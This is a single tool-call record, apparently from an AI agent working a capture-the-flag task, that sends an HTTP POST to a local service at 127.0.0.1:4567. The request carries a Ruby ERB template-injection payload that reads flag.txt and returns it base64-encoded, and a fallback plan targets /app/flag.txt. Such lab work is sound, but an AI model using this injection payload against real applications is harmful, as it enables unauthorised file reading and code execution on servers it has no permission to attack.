# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 响应回显flag.txt的base64内容; 失败则改读/app/flag.txt绝对路径","directly_call_identifier":"read_flag_via_erb_base64","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","packet":"\nPOST /generate HTTP/1.1\nHost: 127.0.0.1:4567\nContent-Type: application/x-www-form-urlencoded\nUser-Agent: Mozilla/5.0\nContent-Length: 66\n\nnumber=1\u0026sentence=%3C%25%3D%20%5BFile.read%28%27flag.txt%27%29%5D.pack%28%27m%27%29%20%25%3E\n","redirect-times":3,"show-request":"no","timeout":10},"identifier":"read_flag_via_erb_base64","next_movements":[{"id":"locate_flag_via_erb","op":"doing"}]}
```

